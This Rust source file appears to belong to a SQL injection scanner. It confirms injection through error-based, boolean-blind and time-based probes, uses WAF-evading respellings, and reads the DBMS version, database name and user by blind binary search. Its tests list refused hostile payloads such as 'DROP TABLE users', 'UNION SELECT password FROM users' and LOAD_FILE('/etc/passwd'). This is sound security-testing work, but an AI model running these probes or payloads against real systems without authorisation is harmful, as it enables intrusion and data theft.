async fn attempt(p: &Pt<'_>, orig: &str, tamper: Tamper) -> Result<Option<Fp>, Stop> {
    let mut ctxs = [Ctx::new(false, tamper), Ctx::new(true, tamper)];
    if p.hints().quoted == Some(true) {
        ctxs.reverse();
    }
    for ctx in ctxs {
        if let Some(fp) = by_error(p, ctx, orig).await? {
            return Ok(Some(fp));
        }
    }
    for ctx in ctxs {
        if let Some(fp) = by_boolean(p, ctx, orig).await? {
            return Ok(Some(fp));
        }
    }
    for ctx in ctxs {
        if let Some(fp) = by_time(p, ctx, orig).await? {
            return Ok(Some(fp));
        }
    }
    Ok(None)
}

/// `%XX` escapes undone (an echoed URL); anything that is not a valid escape stays as it is.
fn percent_decode(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        let hex = |c: u8| char::from(c).to_digit(16);
        match (
            b[i],
            b.get(i + 1).and_then(|c| hex(*c)),
            b.get(i + 2).and_then(|c| hex(*c)),
        ) {
            (b'%', Some(h), Some(l)) => {
                out.push(u8::try_from(h * 16 + l).unwrap_or(b'%'));
                i += 3;
            }
            (c, ..) => {
                out.push(c);
                i += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// The text a database error shows for `expr`: after the marker (or the `~` MySQL's XPath error puts first).
fn read_error(d: Dbms, marker: &str, expr: &str, body: &str) -> Option<String> {
    let end = |c: char| matches!(c, '\'' | '"' | '<' | '&' | '\n' | '\r' | '\\');
    // A page that echoes the payload shows the expression's own text, not its value: that is not proof. The echo may
    // be percent-encoded (an error page quoting the URL) or have its punctuation dropped, so the candidate is decoded
    // and compared with the expression's letters and digits only.
    let squash = |s: &str| {
        s.chars()
            .filter(char::is_ascii_alphanumeric)
            .collect::<String>()
            .to_ascii_uppercase()
    };
    let own = squash(expr);
    let echoed = squash(&format!("{expr} AS INT"));
    let take = |rest: &str| {
        let v: String = rest.chars().take_while(|c| !end(*c)).take(120).collect();
        let v = percent_decode(v.trim());
        let v = v.trim();
        let flat = squash(v);
        (!v.is_empty() && !flat.contains(&own) && !(flat.len() >= 3 && echoed.contains(&flat)))
            .then(|| v.to_string())
    };
    if d == Dbms::MySql {
        return body.match_indices("'~").find_map(|(i, _)| take(&body[i + 2..]));
    }
    // The page may repeat the marker inside the query it echoes (followed by a quote: empty); the first non-empty
    // text after a marker is the value.
    body.match_indices(marker)
        .find_map(|(i, _)| take(&body[i + marker.len()..]))
}

async fn by_error(p: &Pt<'_>, ctx: Ctx, orig: &str) -> Result<Option<Fp>, Stop> {
    for d in p.hints().narrow() {
        let m = p.sh.marker();
        let Some(cond) = d.error_cond(&m, d.version()) else {
            continue;
        };
        let payload = ctx.wrap(orig, &cond);
        let a = go(p, &payload).await?;
        let Some(version) = read_error(d, &m, d.version(), &a.body) else {
            continue;
        };
        p.proven();
        let mut fp = Fp {
            technique: "error-based",
            tamper: ctx.tamper,
            dbms: Some(d),
            version: Some(version),
            database: None,
            user: None,
            payload,
            flow_id: a.flow_id,
            certain: true,
            stage0: p.hints().notes,
        };
        for (slot, expr) in [(0, d.database()), (1, d.user())] {
            let Some(expr) = expr else { continue };
            let m = p.sh.marker();
            let Some(cond) = d.error_cond(&m, expr) else {
                continue;
            };
            let a = go(p, &ctx.wrap(orig, &cond)).await?;
            let v = read_error(d, &m, expr, &a.body);
            if slot == 0 {
                fp.database = v;
            } else {
                fp.user = v;
            }
        }
        return Ok(Some(fp));
    }
    Ok(None)
}

async fn by_boolean(p: &Pt<'_>, ctx: Ctx, orig: &str) -> Result<Option<Fp>, Stop> {
    let base = p.base(orig).await?;
    let t = go(p, &ctx.wrap(orig, "1=1")).await?;
    if !same(&base, &t) {
        return Ok(None);
    }
    let f = go(p, &ctx.wrap(orig, "1=2")).await?;
    if same(&t, &f) {
        return Ok(None);
    }
    // The same again with other constants, so a page that merely varies is not taken for a condition.
    let t2 = go(p, &ctx.wrap(orig, "2=2")).await?;
    let f2 = go(p, &ctx.wrap(orig, "2=3")).await?;
    if !same(&t, &t2) || !same(&f, &f2) {
        return Ok(None);
    }
    let mut fp = Fp {
        technique: "boolean-blind",
        tamper: ctx.tamper,
        dbms: None,
        version: None,
        database: None,
        user: None,
        payload: ctx.wrap(orig, "1=2"),
        flow_id: f.flow_id,
        certain: false,
        stage0: p.hints().notes,
    };
    for d in p.hints().order() {
        let probe = ctx.wrap(orig, d.probe());
        let a = go(p, &probe).await?;
        if same(&a, &t) {
            fp.dbms = Some(d);
            fp.payload = probe;
            fp.flow_id = a.flow_id;
            break;
        }
    }
    p.proven();
    let Some(d) = fp.dbms else {
        return Ok(Some(fp));
    };
    let read = Blind {
        p,
        ctx,
        orig,
        d,
        truth: &t,
    };
    fp.version = read.string(d.version(), MAX_VERSION).await?;
    if let Some(e) = d.database() {
        fp.database = read.string(e, MAX_NAME).await?;
    }
    if let Some(e) = d.user() {
        fp.user = read.string(e, MAX_NAME).await?;
    }
    Ok(Some(fp))
}

/// Reads one allowed expression through the two pages of a boolean-blind injection.
struct Blind<'a> {
    p: &'a Pt<'a>,
    ctx: Ctx,
    orig: &'a str,
    d: Dbms,
    /// The page of a true condition.
    truth: &'a Answer,
}

impl Blind<'_> {
    async fn greater(&self, expr: &str, pos: usize, n: u32) -> Result<bool, Stop> {
        let cond = format!("{}>{n}", self.d.char_code(expr, pos));
        let a = go(self.p, &self.ctx.wrap(self.orig, &cond)).await?;
        Ok(same(&a, self.truth))
    }

    /// Up to `max` characters of `expr`, by binary search on each character's code (printable ASCII; the first
    /// position that is empty ends it).
    async fn string(&self, expr: &str, max: usize) -> Result<Option<String>, Stop> {
        let mut out = String::new();
        for pos in 1..=max {
            if !self.greater(expr, pos, 31).await? {
                break;
            }
            let (mut lo, mut hi) = (31u32, 126u32);
            while hi - lo > 1 {
                let mid = (lo + hi) / 2;
                if self.greater(expr, pos, mid).await? {
                    lo = mid;
                } else {
                    hi = mid;
                }
            }
            out.push(char::from_u32(hi).unwrap_or('?'));
        }
        Ok((!out.is_empty()).then_some(out))
    }
}

/// The proof by time: `slow` takes at least [`DELAY`], `fast` does not, and `slow` takes it again.
async fn timed(p: &Pt<'_>, slow: &str, fast: &str) -> Result<Option<Answer>, Stop> {
    let a = go(p, slow).await?;
    if a.elapsed < DELAY {
        return Ok(None);
    }
    let c = go(p, fast).await?;
    if c.elapsed >= DELAY * 3 / 4 {
        return Ok(None);
    }
    let a2 = go(p, slow).await?;
    Ok((a2.elapsed >= DELAY).then_some(a))
}

async fn by_time(p: &Pt<'_>, ctx: Ctx, orig: &str) -> Result<Option<Fp>, Stop> {
    // A page too slow on its own proves nothing by time.
    if p.base(orig).await?.elapsed >= DELAY * 3 / 4 {
        return Ok(None);
    }
    // When stage 0 or an error message named the family, the other DBMSs' sleeps are not sent.
    for d in p.hints().narrow() {
        let (Some(slow), Some(fast)) = (
            d.delay_payload(ctx, orig, DELAY_SECS),
            d.delay_payload(ctx, orig, 0),
        ) else {
            continue;
        };
        if !safe(&slow) || !safe(&fast) {
            return Err(Stop::Halt);
        }
        if let Some(a) = timed(p, &slow, &fast).await? {
            p.proven();
            return Ok(Some(Fp {
                technique: "time-based",
                tamper: ctx.tamper,
                dbms: Some(d),
                version: None,
                database: None,
                user: None,
                payload: slow,
                flow_id: a.flow_id,
                certain: false,
                stage0: p.hints().notes,
            }));
        }
    }
    Ok(None)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn answer(status: u16, headers: &[(&str, &str)], body: &str) -> Answer {
        Answer {
            status,
            headers: headers
                .iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect(),
            elapsed: Duration::ZERO,
            content_type: "text/html".into(),
            body: body.into(),
            flow_id: 0,
            tls: None,
            raw: Vec::new(),
            session_lost: false,
        }
    }

    #[test]
    fn stage_0_payloads_are_safe() {
        for orig in ["1", "42", "alice", "ab", "x", "John Smith", "a-b_c.d"] {
            let mut all: Vec<String> = quote_probes(orig).to_vec();
            all.extend(arithmetic_probes(orig).into_iter().flatten());
            all.extend(concat_probes(orig).into_iter().flatten().map(|(_, p, _)| p));
            for p in all {
                for q in [false, true] {
                    assert!(safe(&p), "{p}");
                    // And as the original value of a wrapped probe.
                    assert!(safe(&Ctx::new(q, Tamper::Plain).wrap(&p, "1=1")), "{p}");
                }
            }
        }
        assert!(arithmetic_probes("alice").is_none() && arithmetic_probes("1234567890").is_none());
        assert!(concat_probes("x").is_none() && concat_probes("a'b").is_none());
    }

    /// The gap: only tab, newline and carriage return were folded, so another blank hid ` from `, `into ` and `copy `.
    #[test]
    fn other_whitespace_does_not_hide_a_forbidden_word() {
        for blank in [
            "\u{b}", "\u{c}", "\u{a0}", "\u{2003}", "\u{85}", "\u{3000}", "\u{1c}", "  ", "\t \n",
        ] {
            for bad in [
                format!("1 and (select 1{blank}from{blank}secret)"),
                format!("1 and (select 1 from{blank}secret)"),
                format!("1 and (select 1{blank}from secret)"),
                format!("1 into{blank}outfile 'x'"),
                format!("select 1 into{blank}@v"),
                format!("copy{blank}t to stdout"),
                format!("1 and (select 1 from{blank}pg_sleep(2)) and (select 1 from{blank}t)"),
            ] {
                assert!(!safe(&bad), "{bad:?}");
            }
        }
        assert!(!safe("1 and (select 1 from(secret))"));
        // What the check sends is still allowed with any blank in place of its spaces.
        assert!(safe("1 AND 1=(SELECT 1 FROM PG_SLEEP(2))"));
        assert!(safe("1\u{b}AND\u{c}1=1"));
        assert!(safe("1 AND 1=(SELECT 1 FROM\u{a0}PG_SLEEP(2))"));
        assert!(safe(&format!(
            "1 AND {}",
            ORACLE_BANNER.replace("SELECT BANNER", "(SELECT BANNER") + ")"
        )));
    }

    #[test]
    fn pages_are_compared_without_nonces_timestamps_and_tokens() {
        let a = "<p>User: alice</p> <!-- req 0a1b2c3d4e5f at 1764670001 2026-12-02T10:11:12Z csrf 9f8e7d6c5b4a3210 -->";
        let b = "<p>User:   alice</p>\n<!-- req 1a2b3c4d5e6f at 1764670999 2026-12-02T11:22:33Z csrf 1111ffff2222eeee -->";
        assert!(same(&answer(200, &[], a), &answer(200, &[], b)));
        // Words, short numbers and the status still count.
        assert!(!same(
            &answer(200, &[], a),
            &answer(200, &[], &b.replace("alice", "bob"))
        ));
        assert!(!same(&answer(200, &[], "Item 1"), &answer(200, &[], "Item 8")));
        assert!(!same(&answer(200, &[], a), &answer(500, &[], b)));
        assert_eq!(scrub("v 15.4 id 123456"), "v 15.4 id #");
    }

    #[test]
    fn the_hints_order_the_candidates_and_only_error_text_or_stage_0_narrow_them() {
        let mut h = Hints::default();
        assert_eq!(h.order(), ALL.to_vec());
        assert_eq!(h.narrow(), ALL.to_vec());
        h.learn_headers(&[
            ("server".into(), "Microsoft-IIS/10.0".into()),
            ("set-cookie".into(), "ASP.NET_SessionId=abc; path=/".into()),
        ]);
        assert_eq!(h.order()[0], Dbms::Mssql);
        // Headers move a candidate up; none is skipped.
        assert_eq!(h.narrow().len(), ALL.len());
        let mut h = Hints::default();
        h.learn_headers(&[("x-powered-by".into(), "PHP/8.2".into())]);
        assert_eq!(h.order()[0], Dbms::MySql);
        let mut h = Hints::default();
        h.learn_headers(&[("set-cookie".into(), "csrftoken=x".into())]);
        assert_eq!(h.order()[0], Dbms::Postgres);

        // Error text on the page of a lone quote that the unchanged page does not have.
        let base = answer(200, &[], "No such user");
        let mut h = Hints::default();
        h.learn_error(
            &answer(500, &[], "ORA-01756: quoted string not properly terminated"),
            &base,
        );
        assert_eq!(h.narrow(), vec![Dbms::Oracle]);
        assert_eq!(h.order()[0], Dbms::Oracle);
        // A page that talks about the DBMS anyway says nothing.
        let mut h = Hints::default();
        h.learn_error(
            &answer(200, &[], "Powered by PostgreSQL"),
            &answer(200, &[], "Powered by PostgreSQL"),
        );
        assert_eq!(h.narrow(), ALL.to_vec());
        // Two DBMSs named: no verdict.
        let mut h = Hints::default();
        h.learn_error(&answer(500, &[], "mysql or postgres?"), &base);
        assert_eq!(h.narrow(), ALL.to_vec());

        // Stage 0's family, then an error text inside it narrows it further; one outside it does not widen it.
        let mut h = Hints::default();
        h.firm(&[Dbms::Postgres, Dbms::Oracle, Dbms::Sqlite]);
        h.firm(&[Dbms::Oracle]);
        assert_eq!(h.narrow(), vec![Dbms::Oracle]);
        h.firm(&[Dbms::MySql]);
        assert_eq!(h.narrow(), vec![Dbms::Oracle]);
        // The sleep probes of the others are not tried: only the family is walked.
        assert!(h.narrow().iter().all(|d| *d == Dbms::Oracle));
    }

    #[test]
    fn the_default_budget_is_forty() {
        assert_eq!(POINT_BUDGET, 40);
    }

    #[test]
    fn a_caller_hint_moves_one_dbms_up_and_loses_none() {
        let mut h = Hints::default();
        assert_eq!(h.order(), ALL.to_vec());
        h.weigh(Dbms::Mssql, 3);
        let o = h.order();
        assert_eq!(o[0], Dbms::Mssql);
        for d in ALL {
            assert_eq!(o.iter().filter(|x| **x == d).count(), 1);
        }
        // A hint is weak: it narrows nothing, and an unknown name gives none.
        assert!(h.family.is_empty());
        assert_eq!(Dbms::hinted("nonsense"), None);
        assert_eq!(Dbms::hinted("MSSQL"), Some(Dbms::Mssql));
    }

    #[test]
    fn every_payload_is_safe() {
        for d in ALL {
            for ctx in [false, true].into_iter().flat_map(|q| {
                [Tamper::Plain, Tamper::MixedCase, Tamper::Tab, Tamper::Doubled]
                    .into_iter()
                    .map(move |t| Ctx::new(q, t))
            }) {
                let mut conds = vec![d.probe().to_string(), "1=1".into(), "1=2".into()];
                for e in [Some(d.version()), d.database(), d.user()].into_iter().flatten() {
                    conds.push(d.char_code(e, 3));
                    conds.extend(d.error_cond("bsn0123456789", e));
                }
                let mut payloads: Vec<String> = conds.iter().map(|c| ctx.wrap("1", c)).collect();
                for secs in [0, DELAY_SECS] {
                    payloads.extend(d.delay_payload(ctx, "1", secs));
                }
                for p in payloads {
                    assert!(safe(&p), "{d:?} {ctx:?}: {p}");
                }
            }
        }
    }

    #[test]
    fn what_is_not_proof_is_refused() {
        for bad in [
            "1; DROP TABLE users",
            "1 UNION SELECT password FROM users",
            "1 AND 1=1-- -",
            "1 AND (SELECT password FROM users LIMIT 1)='a'",
            "1 AND (SELECT table_name FROM information_schema.tables)",
            "1;WAITFOR DELAY '0:0:2'",
            // A delay is allowed in its one fixed form only.
            "1 WAITFOR DELAY '0:0:2'; DROP TABLE t",
            "1 WAITFOR DELAY '0:0:2' SELECT 1",
            "1 WAITFOR DELAY '0:0:9'",
            "1 WAITFOR DELAY '0:0:2' WAITFOR DELAY '0:0:2'",
            "1 WAITFOR TIME '23:00'",
            "1 WAITFOR DELAY '0:0:x'",
            "1 WAITFOR DELAY '0:0:",
            "1\tWaItFoR\tDELAY\t'0:0:2' AND 1=1-- -",
            "1 AND LOAD_FILE('/etc/passwd')",
            "1 AND 1=1 /* x */",
            "1 AND (SELECT 1 FROM PG_SLEEP(2)) AND (SELECT 1 FROM t)",
            "1 AND (SELECT 1 FROM V$VERSION WHERE ROWNUM=1) AND (SELECT 1 FROM t)",
            "1 AND (SELECT banner FROM v$version)>1",
            // Respelled with tabs or newlines, the meaning is the same and so is the verdict.
            "1\tUNION\tSELECT\tpassword\tFROM\tusers",
            "1\nAND\n(SELECT\tpassword\tFROM\tusers\tLIMIT\t1)='a'",
            "1 aNd (sElEcT 1 fRoM t)",
        ] {
            assert!(!safe(bad), "{bad}");
        }
    }

    #[test]
    fn the_sql_server_delay_is_one_fixed_statement() {
        for (quoted, tamper, secs, want) in [
            (false, Tamper::Plain, 2, "1 WAITFOR DELAY '0:0:2'"),
            (true, Tamper::Plain, 0, "1' WAITFOR DELAY '0:0:0"),
            (false, Tamper::Tab, 2, "1\tWAITFOR\tDELAY\t'0:0:2'"),
            (true, Tamper::MixedCase, 2, "1' WaItFoR DeLaY '0:0:2"),
        ] {
            let p = Dbms::Mssql
                .delay_payload(Ctx::new(quoted, tamper), "1", secs)
                .unwrap();
            assert_eq!(p, want);
            assert!(safe(&p), "{p}");
        }
        for d in [Dbms::Sqlite, Dbms::Oracle] {
            assert_eq!(d.delay_payload(Ctx::new(false, Tamper::Plain), "1", 2), None);
        }
    }

    #[test]
    fn targets_are_host_and_port() {
        assert!(valid_target("shop.example:443"));
        assert!(valid_target("127.0.0.1:8080"));
        assert!(!valid_target("shop.example"));
        assert!(!valid_target("https://shop.example:443"));
        assert!(!valid_target(":80"));
        assert!(!valid_target("a b:80"));
    }

    #[test]
    fn error_text_is_read_after_the_marker_not_from_an_echo() {
        let body = "ERROR: x '' bsn1||(VERSION()) ... invalid input syntax for type integer: \"bsn1PostgreSQL 15.4\"";
        assert_eq!(
            read_error(Dbms::Postgres, "bsn1", "VERSION()", body).as_deref(),
            Some("PostgreSQL 15.4")
        );
        assert_eq!(
            read_error(Dbms::MySql, "", "VERSION()", "XPATH syntax error: '~8.0.36'").as_deref(),
            Some("8.0.36")
        );
        // A page that repeats the payload, HTML-escaped or not, is not an answer.
        let echo = "bsn1&#39;||(VERSION())) AS INT)";
        assert_eq!(read_error(Dbms::Postgres, "bsn1", "VERSION()", echo), None);
        assert_eq!(
            read_error(Dbms::Postgres, "bsn1", "VERSION()", "bsn1 ||(VERSION())"),
            None
        );
        assert_eq!(read_error(Dbms::Mssql, "bsn1", "@@VERSION", "nothing here"), None);
        // Found against Juice Shop: its error page quotes the URL, percent-encoded or with the punctuation dropped.
        let encoded = "Unexpected path: /rest/languages/bsn1%27%7C%7C%28VERSION%28%29%29%29%20AS%20INT";
        assert_eq!(read_error(Dbms::Postgres, "bsn1", "VERSION()", encoded), None);
        let stripped = "Error: Unexpected path: /rest/x/bsn1VERSIONASINT";
        assert_eq!(read_error(Dbms::Postgres, "bsn1", "VERSION()", stripped), None);
        let user = "bsn1CURRENT_DA";
        assert_eq!(
            read_error(Dbms::Postgres, "bsn1", "CURRENT_DATABASE()", user),
            None
        );
        // A real value that was percent-encoded on the way is decoded.
        assert_eq!(
            read_error(Dbms::Postgres, "bsn1", "VERSION()", "\"bsn1PostgreSQL%2015.4\"").as_deref(),
            Some("PostgreSQL 15.4")
        );
    }

    #[test]
    fn respelling_changes_the_spelling_and_nothing_else() {
        assert_eq!(Tamper::Plain.apply("1 AND 2=2"), "1 AND 2=2");
        assert_eq!(Tamper::MixedCase.apply(" AND LENGTH(X)>0"), " AnD LeNgTh(X)>0");
        assert_eq!(Tamper::Tab.apply(" AND 1=1 "), "\tAND\t1=1\t");
        assert_eq!(Tamper::Doubled.apply(" AND 1=1"), " ANANDD 1=1");
        // Quotes and numbers are left alone, so a marker still comes back as sent and `0x7e` stays hex.
        let c = "EXTRACTVALUE(1,CONCAT(0x7e,(VERSION())))";
        assert_eq!(
            Tamper::MixedCase.apply(c),
            "ExTrAcTvAlUe(1,CoNcAt(0x7e,(VeRsIoN())))"
        );
        assert_eq!(
            Tamper::MixedCase.apply("1=CAST(('bsn123'||(X)) AS INT)"),
            "1=CaSt(('bsn123'||(X)) As InT)"
        );
        assert_eq!(Tamper::Tab.apply("a 'x y' b"), "a\t'x y'\tb");
        // The wrapper respells its own AND, never the page's original value.
        assert_eq!(
            Ctx::new(true, Tamper::Doubled).wrap("1", "1=1"),
            "1' ANANDD 1=1 ANANDD '1'='1"
        );
        assert_eq!(Ctx::new(false, Tamper::Tab).wrap("a b", "1=1"), "a b\tAND\t1=1");
    }
}
